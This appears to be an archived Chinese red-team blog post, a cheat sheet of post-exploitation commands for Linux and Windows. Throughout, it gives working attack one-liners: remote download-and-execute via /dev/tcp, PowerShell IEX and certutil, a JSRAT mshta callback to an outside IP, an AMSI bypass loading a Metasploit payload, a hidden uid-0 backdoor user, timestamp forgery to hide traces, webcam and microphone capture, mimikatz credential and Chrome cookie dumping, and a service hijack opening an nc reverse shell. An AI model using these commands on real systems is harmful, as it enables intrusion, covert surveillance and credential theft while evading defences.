---
title: Commands 搜集(持续更新)
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Commands.html
published_at: '2016-10-14'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: LinuxLinux反弹shell后，方便的交互：1python -c 'import pty; pty.spawn("/bin/bash")' 无python时：1expect -c 'spawn bash;interact'
  无wget nc等下载工具时下载文件1exec 5<>/dev/tcp/sec-lab.o...
license: 版权归原作者所有
content_hash: sha256:2fae28f04f7e11ffd9ad6a2091f762a46fe0e321bfa0d07361784755bb873d66
---

> **原文标题**：Commands 搜集(持续更新)
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Commands.html>
> **发布日期**：2016-10-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Linux

Linux反弹shell后，方便的交互：

```swift
python -c 'import pty; pty.spawn("/bin/bash")'
```

无python时：

```kotlin
expect -c 'spawn bash;interact'
```

无wget nc等下载工具时下载文件

```dts
exec 5<>/dev/tcp/sec-lab.org/80 &&echo -e “GET /c.pl HTTP/1.0\n” >&5 && cat<&5 > c.pl
```

修改上传文件时间戳(掩盖入侵痕迹)

```irpf90
touch -r 老文件时间戳 新文件时间戳
```

利用BASH提权

这个要求管理员有su的习惯，我们可以通过它来添加一个id=0的用户
$PROMPT_COMMAND 利用这个变量保存了在主提示符$PS1显示之前需要执行的命令
导入:

```gradle
export PROMPT_COMMAND=”/usr/sbin/useradd -o -u 0 hack &>/dev/null && echo hacker:123456 | /usr/sbin/chpasswd &>/dev/null && unset PROMPT_COMMAND”
```

lsof 命令

```stylus
lsof 1.txt 显示开启文件 abc.txt 的进程
lsof -i :22 知道 22 端口现在运行什么程序
lsof -c nsd 显示 nsd 进程现在打开的文件
lsof -g gid 显示归属 gid 的进程情况
lsof +d /usr/local/ 显示目录下被进程开启的文件
lsof +D /usr/local/ 同上，但是会搜索目录下的目录，时间较长
lsof -d 4 显示使用 fd 为4 的进程
lsof -i [i] 用以显示符合条件的进程情况
```

SSH端口转发
下面文章详细描述了3种方式转发
<http://www.cnblogs.com/david-zhang-index/archive/2012/08/18/2645943.html>

图片马

```fix
Exiftool “-comment<=raj.php” 1.png
```

## Windows

### Powershell 相关

获取无线密码：

```armasm
powershell -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/Get-WLAN-Keys.ps1');Get-Wlan-Keys "
```

提权加账号

```armasm
powershell -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Ridter/Pentest/master/powershell/MyShell/Invoke-MS16-032.ps1');Invoke-MS16-032 -Application cmd.exe -commandline '/c net user evi1cg test123 /add'"
```

下载执行：

```stylus
powershell -w hidden -c (new-object System.Net.WebClient).Downloadfile('http://b.hiphotos.baidu.com/image/pic/item/d009b3de9c82d15825ffd75c840a19d8bd3e42da.jpg','C:\\Users\Public\\test.jpg') & start C:\\Users\\Public\\test.jpg
```

摄像头录像：

```armasm
powershell -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/xorrior/RandomPS-Scripts/master/MiniEye.ps1'); Capture-MiniEye -RecordTime 2 -Path $env:temp\hack.avi"
```

录音:

```armasm
powershell -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Exfiltration/Get-MicrophoneAudio.ps1');Get-MicrophoneAudio -Path $env:TEMP\secret.wav -Length 10 -Alias 'SECRET'"
```

### MSHTA

VBSCRIPT EXEC

```gauss
mshta vbscript:CreateObject("Wscript.Shell").Run("calc.exe",0,true)(window.close)
```

JAVASCRIPT EXEC

```javascript
mshta javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WScript.Shell").run("calc.exe",0,true);try{h.Send();b=h.ResponseText;eval(b);}catch(e){new%20ActiveXObject("WScript.Shell").Run("cmd /c taskkill /f /im mshta.exe",0,true);}
```

### JSRAT

```accesslog
mshta javascript:"\..\mshtml,RunHTMLApplication ";document.write();h=new%20ActiveXObject("WinHttp.WinHttpRequest.5.1");h.Open("GET","http://192.168.2.101:9998/connect",false);try{h.Send();b=h.ResponseText;eval(b);}catch(e){new%20ActiveXObject("WScript.Shell").Run("cmd /c taskkill /f /im mshta.exe",0,true);}
```

### Bypass AMSI:

```stylus
PS C:\> [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

use:

```less
powershell.exe -ExecutionPolicy Bypass -noprofile [Ref].Assembly.GetType(''System.Management.Automation.AmsiUtils'').GetField(''amsiInitFailed'',''NonPublic,Static'').SetValue($null,$true);iex(New-Object Net.WebClient).DownloadString(''http://192.168.230.1/msfpayload.ps1'')
```

### Bypass AV

```sql
sqlite3.exe -cmd "select load_extension('1.txt','EP')"
sqlite3.exe -cmd "select load_extension('\\192.168.1.101\share\1.txt','EP')"
```

### mimikatz

获取vpn密码

```awk
mimikatz.exe privilege::debug token::elevate lsadump::sam lsadump::secrets exit
```

读取chrome cookies

```awk
mimikatz.exe privilege::debug log "dpapi::chrome /in:%localappdata%\google\chrome\USERDA~1\default\cookies /unprotect" exit
mimikatz.exe privilege::debug log "dpapi::chrome /in:%localappdata%\google\chrome\USERDA~1\default\USERDA~1" exit
mimikatz.exe privilege::debug log "dpapi::chrome /in:%localappdata%\google\chrome\USERDA~1\default\LOGIND~1" exit
```

### 提权常用

// What system are we connected to?

```groovy
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

// Get the hostname and username (if available)

```dos
hostname
echo %username%
```

// Get users

```routeros
net users
net user [username]
```

// Networking stuff

```ada
ipconfig /all
```

// Printer?

```arduino
route print
```

// ARP-arific

```dns
arp -A
```

// Active network connections

```ebnf
netstat -ano
```

// Firewall fun (Win XP SP2+ only)

```routeros
netsh firewall show state
netsh firewall show config
```

// Scheduled tasks

```jboss-cli
schtasks /query /fo LIST /v
```

// Running processes to started services

```dos
tasklist /SVC
net start
```

// Driver madness

```ebnf
DRIVERQUERY
```

// WMIC fun (Win 7/8 – XP requires admin)

```nginx
wmic /?
```

//Use wmic_info script!

// WMIC: check patch level

```routeros
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

// Search pathces for given patch

```routeros
wmic qfe get Caption,Description,HotFixID,InstalledOn | findstr /C:"KB.."
```

// AlwaysInstallElevated fun

```taggerscript
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated
```

// Other commands to run to hopefully get what we need

```jboss-cli
dir /s *pass* == *cred* == *vnc* == *.config*
findstr /si password *.xml *.ini *.txt
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```

// Service permissions

```stata
sc query
sc qc [service_name]
```

// Accesschk stuff download [link](https://technet.microsoft.com/en-us/sysinternals/accesschk.aspx)

```erlang-repl
accesschk.exe /accepteula (always do this first!!!!!)
accesschk.exe -ucqv [service_name] (requires sysinternals accesschk!)
accesschk.exe -uwcqv "Authenticated Users" * (won't yield anything on Win 8)
accesschk.exe -ucqv [service_name]
```

// Find all weak folder permissions per drive.

```routeros
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
```

// Find all weak file permissions per drive.

```routeros
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
```

// Binary planting

```routeros
sc config [service_name] binpath= "C:\nc.exe -nv [RHOST] [RPORT] -e C:\WINDOWS\System32\cmd.exe"
sc config [service_name] obj= ".\LocalSystem" password= ""
sc qc [service_name] (to verify!)
net start [service_name]
```

CMD

```gcode
%ProgramData:~0,1%%ProgramData:~9,2% /c echo
```

命令行下载

```vim
certutil -urlcache -split -f example.com/file
```
